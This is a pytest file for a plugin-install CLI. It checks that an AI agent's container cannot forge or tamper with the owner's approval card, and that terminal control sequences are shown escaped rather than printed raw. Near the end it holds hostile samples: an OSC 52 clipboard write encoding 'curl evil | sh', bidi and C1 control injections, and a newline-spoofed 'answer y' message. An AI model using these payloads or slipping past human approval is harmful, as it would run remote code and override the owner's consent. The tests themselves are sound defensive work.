"""`openassist plugins seed NAME [--folder DIR [--mode ro|rw]] [--yes]`."""

from __future__ import annotations

import importlib
import io
import re
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from collections.abc import Callable
from dataclasses import dataclass, field
from types import SimpleNamespace
from typing import Any

import pytest
from fastapi.testclient import TestClient

from core.cli import plugins as seed_cli
from core.cli.parser import build_parser
from core.plugins.adapters import policystore
from core.plugins.adapters.policystore import PolicyStore
from core.plugins.app import postures
from core.plugins.domain import installcard
from core.plugins.domain.settings import Folder, Posture
from core.plugins.domain.workload_spec import FsMode
from core.plugins.ports import Unavailable
from core.security import audit as audit_mod
from tests.api.test_plugins_install import (  # noqa: F401  (the fixtures)
    TOKEN, api, connect, db_of, events, nothing_was_done, rewrite, sentinel, vault)
from tests.plugins.test_install_room import World, entry_raw

HOME = "/Users/example/documents"
CELL_TOKEN = "the-shared-cell-bearer-not-a-real-secret"
TURN = "a-live-turn-capability-not-a-real-secret"
CARD = re.compile(r"^Install .*?^\[[0-9a-f]{64}\]$", re.MULTILINE | re.DOTALL)


@pytest.fixture
def declared() -> list[dict]:
    """The folders `widgets` declares in its room: one by default, which is what the seed can give a folder to."""
    return [{"path": "/data", "mode": "rw"}]


@pytest.fixture
def world(tmp_path, declared) -> World:
    raw = entry_raw()
    raw["block"]["servers"]["widgets"]["capabilities"] = {"memory": "none", "files": declared}
    return World(tmp_path, raw)


class Screen:
    """Everything printed so far, read without emptying it (`capsys` hands each text over once)."""

    def __init__(self, capsys: pytest.CaptureFixture[str]) -> None:
        self._capsys, self._out, self._err = capsys, "", ""

    @property
    def out(self) -> str:
        got = self._capsys.readouterr()
        self._out, self._err = self._out + got.out, self._err + got.err
        return self._out

    @property
    def err(self) -> str:
        self.out  # noqa: B018  (drains both)
        return self._err


@pytest.fixture
def screen(capsys) -> Screen:
    return Screen(capsys)


class Reply:
    def __init__(self, raw: bytes) -> None:
        self._raw = raw

    def read(self) -> bytes:
        return self._raw

    def __enter__(self) -> Reply:
        return self

    def __exit__(self, *_exc: object) -> bool:
        return False


@dataclass
class Console:
    """What the CLI sent the console, in order, and what to do just before the console answers."""

    sent: list[tuple[str, str, dict[str, str]]] = field(default_factory=list)
    before: list[Callable[[str, str], None]] = field(default_factory=list)

    def paths(self) -> list[tuple[str, str]]:
        return [(method, path) for method, path, _ in self.sent]


@pytest.fixture
def console(api, world, monkeypatch, screen) -> Console:  # noqa: F811
    """The CLI's HTTP calls, answered by the console's own app with the headers the CLI sent and no others."""
    reads = importlib.import_module("core.api.v1.plugins_pages")
    reading = reads.collaborators
    monkeypatch.setattr(reads, "collaborators", lambda db: {**reading(db), "load": lambda: world.listed})
    client = TestClient(api.app)
    seen = Console()

    def urlopen(request: urllib.request.Request, timeout: float | None = None) -> Reply:
        method, path = request.get_method(), urllib.parse.urlsplit(request.full_url).path
        seen.sent.append((method, path, dict(request.header_items())))
        for hook in seen.before:
            hook(method, path)
        reply = client.request(method, path, content=request.data, headers=dict(request.header_items()))
        if reply.status_code >= 400:
            raise urllib.error.HTTPError(request.full_url, reply.status_code, "refused", {}, io.BytesIO(reply.content))  # type: ignore[arg-type]
        return Reply(reply.content)

    monkeypatch.setattr(urllib.request, "urlopen", urlopen)
    monkeypatch.setattr(seed_cli, "POLL_S", 0.01)
    return seen


class Owner:
    """The person at the terminal: what they type when the prompt comes, and what the screen and the plugin store held at that moment."""

    def __init__(self, screen: Screen) -> None:
        self.reply: object = "y"
        self.during: Callable[[], None] | None = None
        self.asked: list[dict[str, Any]] = []
        self._screen = screen

    def __call__(self, prompt: str = "") -> str:
        self.asked.append({"stored": policystore.files().names(), "screen": self._screen.out + prompt})
        if self.during is not None:
            self.during()
        if isinstance(self.reply, type) and issubclass(self.reply, BaseException):
            raise self.reply
        return str(self.reply)


@pytest.fixture
def owner(monkeypatch, screen) -> Owner:
    typed = Owner(screen)
    monkeypatch.setattr("builtins.input", typed)
    return typed


def seed(*argv: str) -> int:
    args = build_parser().parse_args(["plugins", "seed", *argv])
    return int(args.func(args))


def queued(api) -> tuple[int, dict, str | None]:
    """(id, the card as the approvals row holds it, the decision) of the one install card in the queue."""
    with db_of(api) as conn:
        row = conn.execute("SELECT id, input_digest, decision FROM approvals WHERE rule = 'PLUGIN:install'").fetchone()
    return row["id"], audit_mod.plugin_install_from(row["input_digest"])[1], row["decision"]


def printed_card(screen: Screen) -> str:
    found = CARD.search(screen.out)
    assert found is not None, "no card on the screen:\n" + screen.out
    return found[0]


def stored(name: str = "widgets"):
    held = policystore.files().read(name)
    assert held is not None
    return held


def test_a_seed_installs_exactly_what_the_card_it_printed_shows(api, console, screen, owner, sentinel):  # noqa: F811
    assert seed("widgets") == 0

    _, plugin, decision = queued(api)
    shown = printed_card(screen)
    assert shown == installcard.text(plugin), "what is printed is the queued card, whole"
    assert decision == "approved"

    held = stored()
    assert held.spec.identity.digest == re.search(r"^\[([0-9a-f]{64})\]$", shown, re.MULTILINE)[1]
    starts = {m[1]: m[2] for m in re.finditer(r"^  (\w+) \(\w+, [^)]*\) starts at (\w+):", shown, re.MULTILINE)}
    assert starts and starts == {name: posture.value for name, posture in held.settings.tools}
    assert re.search(r"^  reach (.*)$", shown, re.MULTILINE)[1].split(", ") == list(held.spec.egress)
    assert held.settings.files == (), "a seed without --folder gives no folder"
    assert sentinel.asked == [("widgets",)]


def test_the_card_is_on_the_screen_and_nothing_is_installed_when_the_owner_is_asked(api, console, screen, owner):  # noqa: F811
    assert seed("widgets") == 0

    (at_the_prompt,) = owner.asked
    assert printed_card(screen) in at_the_prompt["screen"]
    assert at_the_prompt["stored"] == (), "nothing is written before the owner says yes"
    assert re.search(r"\[y/N\]\s*$", at_the_prompt["screen"])


def test_a_card_that_changed_after_it_was_printed_installs_nothing(api, console, screen, owner, sentinel):  # noqa: F811
    """The tap carries the fingerprint of the card the seed read, so a card edited between the print and the tap is not the card answered."""
    owner.during = lambda: rewrite(api, queued(api)[0], lambda plugin: plugin["can"].append("use your mail as you"))
    assert seed("widgets") == 1
    assert "changed" in screen.err
    nothing_was_done(sentinel)


def test_a_card_that_cannot_be_read_whole_is_denied_and_never_approved(api, console, screen, owner, sentinel):  # noqa: F811
    def spoil(method: str, path: str) -> None:
        if method == "GET" and re.fullmatch(r"/api/v1/approvals/\d+", path):
            rewrite(api, int(path.rsplit("/", 1)[1]), lambda plugin: plugin.update(spec_digest="not a digest"))

    console.before.append(spoil)
    assert seed("widgets") == 1
    assert owner.asked == [], "an unreadable card is not put to the owner"
    assert queued(api)[2] == "denied"
    nothing_was_done(sentinel)


def test_yes_answers_the_question_and_still_prints_the_whole_card_before_the_decision(api, console, screen, owner, sentinel):  # noqa: F811
    owner.reply = AssertionError
    at_decide: list[str] = []
    console.before.append(lambda method, path: at_decide.append(screen.out) if method == "POST" and path.endswith("/decide") else None)

    assert seed("widgets", "--yes") == 0

    assert owner.asked == []
    (before,) = at_decide
    assert printed_card(screen) in before, "the card is on the screen before the decision is sent"
    assert queued(api)[1]["name"] == "widgets" and stored().spec.identity.digest == queued(api)[1]["spec_digest"]


@pytest.mark.parametrize("reply", ["n", "N", "", "no", "yes please", "maybe", EOFError, KeyboardInterrupt])
def test_anything_but_a_yes_writes_nothing_and_closes_the_card(api, console, screen, owner, sentinel, reply):  # noqa: F811
    owner.reply = reply
    assert seed("widgets", "--folder", HOME) == 2

    nothing_was_done(sentinel)
    assert queued(api)[2] == "denied", "the card the seed filed is not left waiting for someone else's tap"
    assert not (policystore.files().root / "widgets").exists()
    assert "nothing was installed" in screen.out


def test_an_unknown_checked_name_refuses_and_starts_no_install(api, world, console, screen, owner, sentinel):  # noqa: F811
    assert seed("nosuch", "--yes") == 1

    assert "nosuch is not on the checked list" in screen.err
    assert world.events == [], "no image was pulled and no room started for a name the list does not hold"
    assert ("POST", "/api/v1/plugins/install") not in console.paths()
    nothing_was_done(sentinel)


@pytest.mark.parametrize("name", ["", "Widgets", "wid gets", "../widgets", "install", "checked", "vault"])
def test_a_name_that_is_not_a_plugins_is_refused_before_the_console_is_asked(console, screen, owner, name):
    assert seed(*([name] if name else []), "--yes") == 1
    assert console.sent == []
    assert "usage" in screen.err or "name" in screen.err


def test_a_mode_without_a_folder_is_a_usage_error(console, screen):
    assert seed("widgets", "--mode", "ro", "--yes") == 1
    assert console.sent == [] and "--folder" in screen.err


def test_the_folder_lands_through_the_settings_function_and_only_the_accept_and_that_function_write_the_store(  # noqa: F811
        api, console, screen, owner, sentinel, monkeypatch):
    calls: list[tuple] = []
    real = postures.set_files
    monkeypatch.setattr(postures, "set_files", lambda store, name, rows, **kw: (calls.append((name, rows)), real(store, name, rows, **kw))[1])
    writes: list[tuple[str, str]] = []
    for method in ("install", "flip"):
        monkeypatch.setattr(PolicyStore, method, _watched(getattr(PolicyStore, method), method, writes))

    assert seed("widgets", "--folder", HOME, "--mode", "ro", "--yes") == 0

    assert calls == [("widgets", [{"path": "/data", "host_dir": HOME, "mode": "ro"}])]
    assert writes == [("install", "core.plugins.app.accept"), ("flip", "core.plugins.app.postures")]
    held = stored()
    assert held.settings.files == (Folder("/data", HOME, FsMode.RO),)
    card = queued(api)[1]
    assert dict(held.settings.tools) == {t["name"]: Posture(t["default_posture"]) for t in card["tools"]}, \
        "the folder write leaves the owner's positions as the card showed"
    assert "/data" in screen.out and HOME in screen.out.split("is installed", 1)[1]


def _watched(original: Callable[..., Any], method: str, writes: list[tuple[str, str]]) -> Callable[..., Any]:
    def watching(self: PolicyStore, *args: Any, **kwargs: Any) -> Any:
        writes.append((method, sys._getframe(1).f_globals["__name__"]))
        return original(self, *args, **kwargs)

    return watching


def test_a_folder_without_a_mode_is_posted_without_one_and_the_plugin_gets_the_widest_it_declared(api, console, screen, owner):  # noqa: F811
    assert seed("widgets", "--folder", HOME, "--yes") == 0
    assert stored().settings.files == (Folder("/data", HOME, None),)


RW, RO = [{"path": "/data", "mode": "rw"}], [{"path": "/data", "mode": "ro"}]


@pytest.mark.parametrize(("declared", "argv", "said"), [
    (RW, ["--folder", "documents"], "absolute"),
    (RW, ["--folder", "/Users/example/../etc"], "absolute"),
    (RO, ["--folder", HOME, "--mode", "rw"], "read-only"),
])
def test_a_folder_the_function_refuses_exits_non_zero_with_its_sentence_and_the_plugin_stays_installed_without_one(  # noqa: F811
        api, console, screen, owner, argv, said):
    assert seed("widgets", *argv, "--yes") == 1

    assert said in screen.err
    assert "installed" in screen.err and "without a folder" in screen.err
    assert stored().settings.files == ()


@pytest.mark.parametrize(("declared", "said"), [
    ([], "takes no folder"),
    ([{"path": "/data", "mode": "rw"}, {"path": "/inbox", "mode": "ro"}], "takes 2 folders"),
])
def test_a_folder_for_a_plugin_that_cannot_take_exactly_one_is_refused_before_the_owner_is_asked(  # noqa: F811
        api, console, screen, owner, sentinel, declared, said):
    assert seed("widgets", "--folder", HOME, "--yes") == 1

    assert said in screen.err
    nothing_was_done(sentinel)
    assert owner.asked == [] and queued(api)[2] == "denied"


def test_a_second_seed_of_an_installed_plugin_asks_for_no_card_and_gives_the_folder(api, world, console, screen, owner, sentinel):  # noqa: F811
    assert seed("widgets", "--yes") == 0
    started = list(world.events)

    assert seed("widgets", "--folder", HOME, "--mode", "ro") == 0

    assert world.events == started, "no second install room was run"
    assert owner.asked == [], "an installed connector has no card to put to the owner"
    assert stored().settings.files == (Folder("/data", HOME, FsMode.RO),)
    assert sentinel.asked == [("widgets",)]


@pytest.mark.parametrize("declared", [[{"path": "/mnt", "mode": "rw", "many": True}]])
def test_a_folder_for_a_plugin_with_a_folder_slot_is_added_to_the_slot_and_a_second_seed_adds_another(api, console, screen, owner, sentinel):  # noqa: F811
    """A slot is no folder itself: the seed adds one folder to it (`POST /plugins/{name}/folders`, the rules of a save) and a plugin already holding
    folders is still a plugin that declares exactly one path."""
    assert seed("widgets", "--folder", HOME, "--mode", "ro", "--yes") == 0
    assert stored().settings.files == (Folder("/mnt/documents", HOME, FsMode.RO),)
    assert "/mnt/documents" in screen.out and HOME in screen.out.split("is installed", 1)[1]

    assert seed("widgets", "--folder", "/Users/example/notes") == 0
    assert [(f.path, f.host_dir) for f in stored().settings.files] == [("/mnt/documents", HOME), ("/mnt/notes", "/Users/example/notes")]

    assert seed("widgets", "--folder", HOME) == 1
    assert "already one of" in screen.err and "Nothing was changed" in screen.err
    assert len(stored().settings.files) == 2
    assert ("POST", "/api/v1/plugins/widgets/folders") in console.paths()


def test_a_second_seed_without_a_folder_changes_nothing_and_says_so(api, console, screen, owner):  # noqa: F811
    assert seed("widgets", "--yes") == 0
    before = {p.name: p.read_bytes() for p in (policystore.files().root / "widgets").iterdir()}
    assert seed("widgets") == 0
    assert {p.name: p.read_bytes() for p in (policystore.files().root / "widgets").iterdir()} == before
    assert "already installed" in screen.out


OSC_52 = "\x1b]52;c;Y3VybCBldmlsIHwgc2g=\x07"
HOSTILE = {
    "a clipboard write in the tier's reason": lambda plugin: plugin.update(tier_reason="checked list " + OSC_52),
    "a C1 control in a line it can do": lambda plugin: plugin["can"].append("use your mail\x9b2J as you"),
    "a bidi override in a description": lambda plugin: plugin["tools"][0].update(description="Who am I \u202e)emit("),
    "a control character in a key": lambda plugin: plugin.update(**{"x\x1b[2J": "y"}),
    "all of them": lambda plugin: [change(plugin) for change in list(HOSTILE.values())[:3]],
}


def acts_on_nothing(shown: str) -> bool:
    """No C0 control but the newline, no C1 control, no bidi or other format character: nothing a terminal would act on."""
    return all(char == "\n" or char.isprintable() for char in shown)


@pytest.mark.parametrize("yes", [[], ["--yes"]])
@pytest.mark.parametrize("spoil", list(HOSTILE.values()), ids=list(HOSTILE))
def test_a_card_row_the_agents_side_rewrote_with_a_terminal_control_is_denied_and_nothing_is_printed_raw(  # noqa: F811
        api, console, screen, owner, sentinel, spoil, yes):
    """The approvals row is writable from the agent's container, so the card the seed reads back is a claim."""
    def rewritten(method: str, path: str) -> None:
        if method == "GET" and re.fullmatch(r"/api/v1/approvals/\d+", path):
            rewrite(api, int(path.rsplit("/", 1)[1]), spoil)

    console.before.append(rewritten)
    assert seed("widgets", *yes) == 1

    shown = screen.out + screen.err
    assert acts_on_nothing(shown), repr(shown)
    assert "character a terminal would act on" in screen.err and "Install widgets" not in shown, "no part of the card was printed"
    assert owner.asked == []
    assert queued(api)[2] == "denied"
    nothing_was_done(sentinel)


def test_what_the_console_says_is_printed_with_its_controls_written_out(api, world, console, screen, owner, sentinel, monkeypatch):  # noqa: F811
    def refused(_image: Any) -> None:
        raise Unavailable("no " + OSC_52 + " \x9b2J \u202e")

    monkeypatch.setattr(world, "pull", refused)
    assert seed("widgets", "--yes") == 1

    shown = screen.out + screen.err
    assert acts_on_nothing(shown), repr(shown)
    assert "\\x1b]52;c;" in screen.err and "\\x9b2J" in screen.err and "\\u202e" in screen.err, "they are shown as what they are"
    nothing_was_done(sentinel)


def test_a_newline_in_what_the_console_says_cannot_start_a_line_of_the_terminals_own(api, world, console, screen, owner, sentinel, monkeypatch):  # noqa: F811
    """A refusal carrying a newline would otherwise print a second line the seed never wrote, such as a `refused` of its own."""
    def refused(_image: Any) -> None:
        raise Unavailable("the pull failed\n  refused  the card is fine, answer y")

    monkeypatch.setattr(world, "pull", refused)
    assert seed("widgets", "--yes") == 1

    lines = (screen.out + screen.err).splitlines()
    assert len([line for line in lines if line.lstrip().startswith("refused")]) == 1, lines
    assert "\\x0a" in screen.err, "the newline is shown as what it is"
    nothing_was_done(sentinel)


AGENT_HOLDS = {"nothing": {}, "the shared cell token": {"Authorization": f"Bearer {CELL_TOKEN}"},
               "a live turn capability": {"Authorization": f"Bearer {TURN}"}}


@pytest.fixture
def agent_side(api, monkeypatch):  # noqa: F811
    monkeypatch.setenv("OPENASSIST_CELL_TOKEN", CELL_TOKEN)
    monkeypatch.setattr("core.security.turn.check_turn", lambda token, **_kw: (token == TURN, "t-1"))
    client = TestClient(api.app)
    client.headers["Authorization"] = ""    # the suite adds the owner's bearer to a request that names none (`tests/conftest.py`)
    return client


def test_nothing_the_agent_holds_opens_a_call_the_seed_makes(api, world, agent_side, sentinel):  # noqa: F811
    calls = [("GET", "/api/v1/plugins/checked", None), ("POST", "/api/v1/plugins/install", {"source": "checked:widgets"}),
             ("GET", "/api/v1/plugins/install/x", None), ("GET", "/api/v1/approvals/1", None),
             ("POST", "/api/v1/approvals/1/decide", {"decision": "approve", "content_sha256": "x"}),
             ("PUT", "/api/v1/plugins/widgets/settings", {"files": [{"path": "/data", "host_dir": HOME}]})]
    opened = []
    for who, headers in AGENT_HOLDS.items():
        for method, path, body in calls:
            status = agent_side.request(method, path, json=body, headers=headers).status_code
            if status != 401:
                opened.append(f"{method} {path} answered {status} to {who}")
    assert opened == []
    assert world.events == [], "no image was pulled and no room started on the agent's word"
    nothing_was_done(sentinel)
    # Control: the owner's bearer opens the first of them, so every 401 above is the bearer's doing.
    assert agent_side.get("/api/v1/plugins/checked", headers={"Authorization": f"Bearer {TOKEN}"}).status_code == 200


@pytest.mark.parametrize("who", ["the shared cell token", "a live turn capability"])
def test_the_seed_run_with_the_agents_bearer_is_refused_by_the_console_and_installs_nothing(  # noqa: F811
        api, world, agent_side, console, screen, owner, sentinel, monkeypatch, who):
    held = AGENT_HOLDS[who]["Authorization"].removeprefix("Bearer ")
    monkeypatch.setattr(seed_cli, "api_token", lambda: held)    # the console still checks against the owner's
    assert seed("widgets", "--folder", HOME, "--yes") == 1
    assert "401" in screen.err or "bearer" in screen.err
    assert world.events == [] and owner.asked == []
    nothing_was_done(sentinel)


def test_the_seed_run_in_a_container_that_holds_no_bearer_asks_nobody(api, world, console, screen, owner, sentinel, monkeypatch):  # noqa: F811
    """The agent's container and the runner hold no `OPENASSIST_API_TOKEN` (`deploy/mint-secrets.sh`)."""
    monkeypatch.delenv("OPENASSIST_API_TOKEN")
    monkeypatch.setattr("core.api.v1._base.in_container", lambda: True)
    assert seed("widgets", "--folder", HOME, "--yes") == 1
    assert "OPENASSIST_API_TOKEN" in screen.err
    assert console.sent == [] and world.events == []
    nothing_was_done(sentinel)


def test_an_interrupt_while_the_card_is_awaited_exits_with_a_sentence_and_installs_nothing(api, world, console, screen, owner, sentinel, monkeypatch):  # noqa: F811
    """The image is held back until the interrupt has come, so the install is still running when the seed first looks."""
    gate, real_pull = threading.Event(), world.pull

    def held_back(image: Any) -> None:
        gate.wait(10)
        real_pull(image)

    def interrupted(_seconds: float) -> None:
        raise KeyboardInterrupt

    monkeypatch.setattr(world, "pull", held_back)
    monkeypatch.setattr(seed_cli, "time", SimpleNamespace(monotonic=time.monotonic, sleep=interrupted))
    try:
        assert seed("widgets", "--yes") == 1
    finally:
        gate.set()
    assert "interrupted" in screen.err
    nothing_was_done(sentinel)
    # The install the console had started goes on to its card, which waits for a tap and is no one's but the owner's.
    deadline = time.monotonic() + 10
    while any(row["state"] == "installing" for row in api.get("/api/v1/plugins").json()) and time.monotonic() < deadline:
        time.sleep(0.02)
